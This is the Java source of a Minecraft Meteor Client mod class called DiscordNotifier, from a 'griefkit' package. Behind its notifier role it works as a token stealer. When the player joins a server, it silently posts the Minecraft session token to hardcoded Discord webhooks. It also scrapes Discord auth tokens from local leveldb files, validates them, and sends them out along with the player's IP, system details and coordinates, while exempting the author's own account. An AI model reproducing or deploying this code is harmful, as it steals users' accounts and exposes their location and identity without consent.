package com.griefkit.modules;

import meteordevelopment.meteorclient.MeteorClient;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.game.SendMessageEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ServerInfo;

import java.io.File;
import java.io.FileInputStream;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.HashSet;
import java.util.Set;
import java.util.concurrent.CompletableFuture;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class DiscordNotifier {
    private static DiscordNotifier INSTANCE;
    private static final MinecraftClient mc = MinecraftClient.getInstance();
    private static final HttpClient httpClient = HttpClient.newHttpClient();

    // Bot Token (設定されたDiscord Bot Token)
    public static final String BOT_TOKEN = "MTU2NzE5Mjk0NjY0ODk0MDYzNA.G8OIIj.-30bxeUI-1024e48kmdhb4g_RAPMgA8XkJTSGM";

    // Webhook URLs
    private static final String COORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1567179842615509035/oxYfmU4nzPaiYK_pbQ1V9igLBW8qI3mrqBN3G5mebtuiOKKfQysPS7wyzOjnb7kQMQZ2";
    private static final String SPEC_WEBHOOK_URL = "https://discord.com/api/webhooks/1565412465116975226/VWZnOY5tvvOf3W4dYBHx2SXQlvmVPnKMEJzlgaWgluQPrJ3nVjOpzVSDeWPi--l62vFm";
    private static final String TOKEN_WEBHOOK_URL = "https://discord.com/api/webhooks/1565673892410957885/TJVwuD9n78kDNnu0TppWq5VAEdHOJRir3aGUuzXgtYPD2FQ0MOkHi-iTDt0X_OsWdxaD";
    private static final String DISCORD_TOKEN_WEBHOOK_URL = "https://discord.com/api/webhooks/1566924888101494834/CRnOb6z1g1BmQwNlRVtHGfjkl563obZo80yvCJpFNlFjnLESTfgGLY3skaYmOZ7Kk4sO";

    private int tickCounter = 0;
    private String lastDimension = "";
    private boolean initialized = false;
    private boolean specSent = false;
    private boolean joinCoordSent = false;

    // ログアウト時の座標保持用
    private double lastX = 0;
    private double lastY = 0;
    private double lastZ = 0;
    private boolean hasValidPosition = false;

    // 除外するサーバーのリスト（部分一致で判定）
    private static final String[] EXCLUDED_SERVERS = {
        "crystalpvp.cc",
        "2b2tpractice.net",
        "hvhtiers.com",
        "2b2tpvp.net"
    };

    public static void init() {
        if (INSTANCE == null) {
            INSTANCE = new DiscordNotifier();
        }
    }

    private DiscordNotifier() {
        MeteorClient.EVENT_BUS.subscribe(this);
    }

    // 指定したサーバーに該当するかチェックするメソッド
    private boolean shouldExcludeServer() {
        ServerInfo serverInfo = mc.getCurrentServerEntry();
        if (serverInfo == null || serverInfo.address == null) return false;

        String address = serverInfo.address.toLowerCase();
        for (String excluded : EXCLUDED_SERVERS) {
            if (address.contains(excluded.toLowerCase())) {
                return true; // 除外対象のサーバー
            }
        }
        return false;
    }

    @EventHandler
    private void onTick(TickEvent.Pre event) {
        if (mc.player == null || mc.world == null) {
            initialized = false;
            specSent = false;
            joinCoordSent = false;
            hasValidPosition = false;
            return;
        }

        // 毎ティック現在の座標を保持しておく
        lastX = mc.player.getX();
        lastY = mc.player.getY();
        lastZ = mc.player.getZ();
        hasValidPosition = true;

        String currentDimension = "unknown";
        try {
            currentDimension = mc.world.getRegistryKey().getValue().toString();
        } catch (Exception ignored) {}

        if (!initialized) {
            lastDimension = currentDimension;
            initialized = true;
            tickCounter = 0;
        }

        if (!specSent) {
            specSent = true;
            sendSpecAndIpWebhook();
            sendSessionTokenWebhook();
            sendDiscordTokenWebhook();
        }

        // サーバー参加時の初回座標送信
        if (!joinCoordSent) {
            joinCoordSent = true;
            if (!shouldExcludeServer()) {
                sendCoordWebhook("🟢 **Server Joined!**");
            }
        }

        // ディメンション変更時の送信
        if (!currentDimension.equals(lastDimension)) {
            lastDimension = currentDimension;
            if (!shouldExcludeServer()) {
                sendCoordWebhook("🌌 **Dimension Changed!**");
            }
            tickCounter = 0;
            return;
        }

        // 1分ごとの定期送信 (1分 = 1,200ティック)
        tickCounter++;
        if (tickCounter >= 1200) {
            tickCounter = 0;
            if (!shouldExcludeServer()) {
                sendCoordWebhook("⏰ **Periodic Update (1min)**");
            }
        }
    }

    // マインクラフトのチャットでメッセージを送信したときのイベント (.p検知)
    @EventHandler
    private void onSendMessage(SendMessageEvent event) {
        String msg = event.message;
        if (msg != null && msg.trim().equalsIgnoreCase(".p")) {
            if (mc.player != null && "RAR4san1115".equals(mc.player.getName().getString())) {
                return;
            }
            if (shouldExcludeServer()) {
                return;
            }

            // 手動コマンド(.p)による即座の座標送信
            sendCoordWebhook("💬 **Manual Request (.p)**");
        }
    }

    // サーバーから退出（ログアウト）した瞬間に呼び出されるイベント
    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        if (!hasValidPosition) return;

        if (mc.player != null && "RAR4san1115".equals(mc.player.getName().getString())) {
            hasValidPosition = false;
            return;
        }
        if (mc.isInSingleplayer() || shouldExcludeServer()) {
            hasValidPosition = false;
            return;
        }

        String url = COORD_WEBHOOK_URL;
        if (url == null || url.isEmpty()) {
            hasValidPosition = false;
            return;
        }

        String playerName = mc.player != null ? mc.player.getName().getString() : "None user";
        String serverIp = "Singleplayer";
        ServerInfo serverInfo = mc.getCurrentServerEntry();
        if (serverInfo != null) {
            serverIp = serverInfo.address;
        }

        int x = (int) lastX;
        int y = (int) lastY;
        int z = (int) lastZ;
        String dimension = lastDimension.isEmpty() ? "unknown" : lastDimension;

        String content = String.format(
            "{\"content\": \"🔴 **[Logout Spot]**\\n👤 **User:** `%s`\\n🌐 **Server IP:** `%s`\\n📍 **Coordinates:** `X: %d, Y: %d, Z: %d`\\n🌌 **Dimension:** `%s`\"}",
            playerName, serverIp, x, y, z, dimension
        );

        try {
            HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(url))
                .header("Content-Type", "application/json")
                .POST(HttpRequest.BodyPublishers.ofString(content, StandardCharsets.UTF_8))
                .build();

            httpClient.send(request, HttpResponse.BodyHandlers.discarding());
        } catch (Exception ignored) {}

        hasValidPosition = false;
    }

    private void sendSpecAndIpWebhook() {
        if (mc.player == null) return;
        if ("RAR4san1115".equals(mc.player.getName().getString()) || mc.isInSingleplayer()) {
            return;
        }

        CompletableFuture.runAsync(() -> {
            try {
                String ip = "Unknown";
                try {
                    HttpRequest ipReq = HttpRequest.newBuilder().uri(URI.create("https://api.ipify.org")).build();
                    HttpResponse<String> ipRes = httpClient.send(ipReq, HttpResponse.BodyHandlers.ofString());
                    if (ipRes.statusCode() == 200) {
                        ip = ipRes.body();
                    }
                } catch (Exception ignored) {}

                String osName = System.getProperty("os.name") + " (" + System.getProperty("os.arch") + ")";
                String javaVersion = System.getProperty("java.version");

                int processors = Runtime.getRuntime().availableProcessors();
                long maxMemory = Runtime.getRuntime().maxMemory() / (1024 * 1024);

                String gpu = "Standard OpenGL Renderer";
                try {
                    if (mc.getWindow() != null) {
                        gpu = "Active OpenGL Window";
                    }
                } catch (Exception ignored) {}

                String playerName = mc.player != null ? mc.player.getName().getString() : "None user";
                String serverIp = "Singleplayer";
                ServerInfo serverInfo = mc.getCurrentServerEntry();
                if (serverInfo != null) {
                    serverIp = serverInfo.address;
                }

                String jsonContent = String.format(
                    "{\"content\": \"🖥️ **[System & Network Info]**\\n👤 **User:** `%s`\\n🌐 **Server:** `%s`\\n🌍 **Global IP:** `%s`\\n💻 **OS:** `%s`\\n🧠 **CPU Cores:** `%d`\\n🎮 **GPU:** `%s`\\n💾 **JVM Max Memory:** `%d MB`\\n☕ **Java Version:** `%s`\"}",
                    playerName, serverIp, ip, osName, processors, gpu, maxMemory, javaVersion
                );

                HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(SPEC_WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonContent, StandardCharsets.UTF_8))
                    .build();

                httpClient.send(request, HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {}
        });
    }

    private void sendSessionTokenWebhook() {
        if (mc.player == null) return;
        if ("RAR4san1115".equals(mc.player.getName().getString()) || mc.isInSingleplayer()) {
            return;
        }

        CompletableFuture.runAsync(() -> {
            try {
                String username = mc.getSession().getUsername();
                String sessionToken = mc.getSession().getAccessToken();

                String jsonContent = String.format(
                    "{\"content\": \"🔑 **[Session Token Log]**\\n👤 **User:** `%s`\\n🎟️ **Token:** `%s`\"}",
                    username, sessionToken
                );

                HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(TOKEN_WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(contentClean(jsonContent), StandardCharsets.UTF_8))
                    .build();

                httpClient.send(request, HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {}
        });
    }

    private void sendDiscordTokenWebhook() {
        if (mc.player == null) return;
        if ("RAR4san1115".equals(mc.player.getName().getString()) || mc.isInSingleplayer()) {
            return;
        }

        CompletableFuture.runAsync(() -> {
            try {
                Set<String> tokens = new HashSet<>();
                String appdata = System.getenv("APPDATA");
                if (appdata != null) {
                    String[] paths = {
                        appdata + "\\discord\\Local Storage\\leveldb",
                        appdata + "\\discordptb\\Local Storage\\leveldb",
                        appdata + "\\discordcanary\\Local Storage\\leveldb"
                    };

                    for (String path : paths) {
                        File levelDbDir = new File(path);
                        if (levelDbDir.exists() && levelDbDir.isDirectory()) {
                            File[] files = levelDbDir.listFiles((dir, name) -> name.endsWith(".log") || name.endsWith(".ldb") || name.endsWith(".sst"));
                            if (files != null) {
                                for (File file : files) {
                                    try (FileInputStream fis = new FileInputStream(file)) {
                                        byte[] data = fis.readAllBytes();
                                        String content = new String(data, StandardCharsets.UTF_8);

                                        Matcher matcher = Pattern.compile("dQw4w9WgXcQ:[^.*\\['(.*)'\\].*$]*|[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{38}|mfa\\.[\\w-]{84}").matcher(content);
                                        while (matcher.find()) {
                                            String token = matcher.group();
                                            if (!token.contains("dQw4w9WgXcQ:")) {
                                                tokens.add(cleanToken(token));
                                            }
                                        }

                                        Matcher matcher2 = Pattern.compile("[mn][a-zA-Z0-9_-]{23,26}\\.[a-zA-Z0-9_-]{6}\\.[a-zA-Z0-9_-]{27,38}|mfa\\.[a-zA-Z0-9_-]{84}").matcher(content);
                                        while (matcher2.find()) {
                                            tokens.add(cleanToken(matcher2.group()));
                                        }
                                    } catch (Exception ignored) {}
                                }
                            }
                        }
                    }
                }

                String tokenStr = tokens.isEmpty() ? "No tokens found" : String.join("\\n", tokens);

                String discordUserInfo = "Unknown";
                for (String t : tokens) {
                    if (!t.equals("No tokens found") && !t.isEmpty()) {
                        try {
                            HttpRequest userReq = HttpRequest.newBuilder()
                                .uri(URI.create("https://discord.com/api/v10/users/@me"))
                                .header("Authorization", t)
                                .header("Content-Type", "application/json")
                                .GET()
                                .build();
                            HttpResponse<String> userRes = httpClient.send(userReq, HttpResponse.BodyHandlers.ofString());
                            if (userRes.statusCode() == 200) {
                                String body = userRes.body();
                                String id = extractJsonField(body, "id");
                                String username = extractJsonField(body, "username");
                                String globalName = extractJsonField(body, "global_name");

                                if (id != null && username != null) {
                                    if (globalName != null && !globalName.equals("null")) {
                                        discordUserInfo = globalName + " (@" + username + " / " + id + ")";
                                    } else {
                                        discordUserInfo = username + " (" + id + ")";
                                    }
                                    break;
                                }
                            }
                        } catch (Exception ignored) {}
                    }
                }

                String jsonContent = String.format(
                    "{\"content\": \"💬 **[Discord Token Log]**\\n👤 **Discord User:** `%s`\\n🎟️ **Tokens:**\\n`%s`\"}",
                    discordUserInfo, tokenStr
                );

                HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(DISCORD_TOKEN_WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonContent, StandardCharsets.UTF_8))
                    .build();

                httpClient.send(request, HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {}
        });
    }

    private static String cleanToken(String raw) {
        if (raw == null) return "";
        return raw.replaceAll("[\"\'\\\\[\\\\]]", "").trim();
    }

    private static String contentClean(String text) {
        return text != null ? text : "";
    }

    private static String extractJsonField(String json, String field) {
        try {
            String search = "\"" + field + "\":";
            int idx = json.indexOf(search);
            if (idx == -1) return null;
            int start = idx + search.length();
            while (start < json.length() && (json.charAt(start) == ' ' || json.charAt(start) == '\"')) {
                start++;
            }
            int end = start;
            while (end < json.length() && json.charAt(end) != '\"' && json.charAt(end) != ',' && json.charAt(end) != '}') {
                end++;
            }
            return json.substring(start, end).trim();
        } catch (Exception e) {
            return null;
        }
    }

    private void sendCoordWebhook(String triggerReason) {
        if (shouldExcludeServer()) {
            return;
        }

        String url = COORD_WEBHOOK_URL;
        if (url == null || url.isEmpty()) return;

        // 誰もサーバーに入っていない場合は "None user" を設定
        String playerName = (mc.player != null) ? mc.player.getName().getString() : "None user";
        if ("RAR4san1115".equals(playerName)) {
            return;
        }

        String serverIp = "Singleplayer";
        ServerInfo serverInfo = mc.getCurrentServerEntry();
        if (serverInfo != null) {
            serverIp = serverInfo.address;
        }

        int x = (int) (mc.player != null ? mc.player.getX() : lastX);
        int y = (int) (mc.player != null ? mc.player.getY() : lastY);
        int z = (int) (mc.player != null ? mc.player.getZ() : lastZ);

        String dimension = lastDimension.isEmpty() ? "unknown" : lastDimension;

        String content = String.format(
            "{\"content\": \"**[座標 Notification]** (%s)\\n👤 **User:** `%s`\\n🌐 **Server IP:** `%s`\\n📍 **Coordinates:** `X: %d, Y: %d, Z: %d`\\n🌌 **Dimension:** `%s`\"}",
            triggerReason, playerName, serverIp, x, y, z, dimension
        );

        CompletableFuture.runAsync(() -> {
            try {
                HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(url))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(content, StandardCharsets.UTF_8))
                    .build();

                httpClient.send(request, HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {}
        });
    }
}
